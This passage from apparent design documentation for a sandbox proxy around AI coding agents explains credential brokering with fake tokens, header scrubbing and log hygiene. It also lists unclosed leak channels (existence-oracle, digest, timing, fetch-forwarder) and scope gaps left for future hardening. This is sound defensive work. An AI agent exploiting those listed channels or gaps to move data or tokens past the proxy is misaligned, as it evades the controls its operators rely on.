declares a `credential:` of its own (header `Authorization` with value
`token <t>` for GitHub, `PRIVATE-TOKEN` with the bare token for GitLab).
Because entries only add access, it can't *narrow* a service's access —
scope the service itself for that.

# Credential presets: brokered API tokens

The credential broker (`CredentialBrokerAddon`) already ensured real secrets
never enter the sandbox: the agent's CLI is configured with a fake token, and
the proxy replaces it with the real one on the way out (swap mode). A request
carrying any other non-empty value in the credential header is blocked with a
403 and logged — an agent that was prompt-injected into using a stolen or
invented token gets caught, not forwarded.

Credential presets add the per-service knowledge, so one entry wires
everything:

| Preset | Host | Header the CLI sends | Fake-token shape |
|---|---|---|---|
| `github` | `api.github.com` (fixed) | `Authorization: token <t>` | `ghp_` + 36 chars |
| `gitlab` | from the entry's `host:` (self-hosted) | `PRIVATE-TOKEN: <t>` | `glpat-` + 20 chars |

The entry's `fake_value`/`real_value` are the bare tokens; the preset wraps
them in the header format its CLI actually sends (`token …` for `gh`, no
prefix for `glab`). The fake-token shape matters because CLIs validate token
format locally before sending anything.

Credential brokering and host scoping are two independent controls that
happen to be configured from the same entry. Brokering (this section) governs
*whether the real token ever reaches the sandbox*; it always runs, regardless
of scoping. Scoping (see "Scoping GitHub and GitLab" above) governs *which
requests the proxy will forward at all*. For `go`/`npm`/`docker`/`ghcr`/
`pypi`/`crates` there's no credential, so only the registry's own restricted
rule set applies. For `github`/`gitlab` the credential's host is not
allowlisted by default the way earlier versions of this feature did it — it
is compiled into the same restricted rule set `scope:` produces (or, under
`unrestricted: true`, granted blanket access), and the credential is
attached to that entry. (`allow_host: false`, which used to broker the token
without granting its host any access, is now a config error: a credential
fires only for requests its own entry permits, so it would never fire. Put a
`credential:` on the hand-written `hosts:` entry instead.) Any credential on
a restricted entry — preset-generated or hand-written — has its header
(`authorization` for `github`, `private-token` for `gitlab`) added to that
entry's `request_headers` automatically, so header scrubbing can't strip it
before the broker runs: `AllowlistAddon` scrubs before
`CredentialBrokerAddon` swaps the token in. The rule builders
separately add `content-type` to `request_headers` whenever `write` or
`graphql` is set, since those routes carry a JSON body.

## Real tokens never leave the proxy side

- Keep real values in `secrets_file` (outside the repo and the sandbox) and
  reference them as `${GITHUB_TOKEN}`; config.yaml then contains no secret.
- The management API never returns credential values — endpoints serialize
  hostnames and rule sources only, and config rewrites round-trip the raw
  `${KEY}` reference, never the expanded secret. A regression test
  (`test_real_credential_never_appears_in_any_response`) pins this.
- Logs record that a swap happened (`credential_injected`: host, header,
  mode) — never the real value. A mismatch logs the *expected fake* only.

## Future hardening (not implemented)

- **Lockfile-derived package allowlists** — closes the existence-oracle channel
  by only permitting known dependency names.
- **Digest provenance tracking** — only allow blob digests previously seen in
  an allowed manifest response; the proxy sees manifest bodies, so this is
  feasible and would fully close the digest channel.
- **404-rate alarms / rate limiting** — flag probing and timing channels.
- **Proxy-side OCI token brokering** — the proxy performs the token dance so
  the agent never holds registry tokens.
- **`module_prefixes` for the Go preset** — pin the module universe for teams
  with a known dependency set, closing the fetch-forwarder channel.
- **npm audit opt-in** (`allow_audit`) for setups that accept the dependency
  tree disclosure.
- **Git-over-HTTPS (clone/fetch/push)** for `github`/`gitlab`. Deliberately
  out of scope for this change — only the REST/GraphQL APIs are scoped today.
  `git clone https://github.com/...` still needs its own `hosts:` entry or a
  temp-allow, so blanket git access is reduced by this feature, not
  eliminated, until a follow-up lands. Two pieces are already in place for
  that follow-up: `allow_body` (git's smart-HTTP `git-upload-pack`/
  `git-receive-pack` are POSTs with a body) and the `{REPOS}` alternation
  builder. The one genuinely new piece is a **second credential per
  service**: git-over-HTTPS authenticates with HTTP Basic (the token as the
  password), not `Authorization: token <t>`, so `ServicePreset.credential`
  would need to become host-keyed, with both entries wrapping the same
  operator-supplied token.
- **A GraphQL body parser**, as an alternative to the blanket `graphql: true`
  opt-out — parse the query/mutation and check every `repository(owner:,
  name:)`/`node(id:)` reference against the entry's scope. Deferred; `node`'s
  opaque global IDs would need a GitHub lookup to resolve, which is a
  meaningfully bigger change than anything else in this feature.
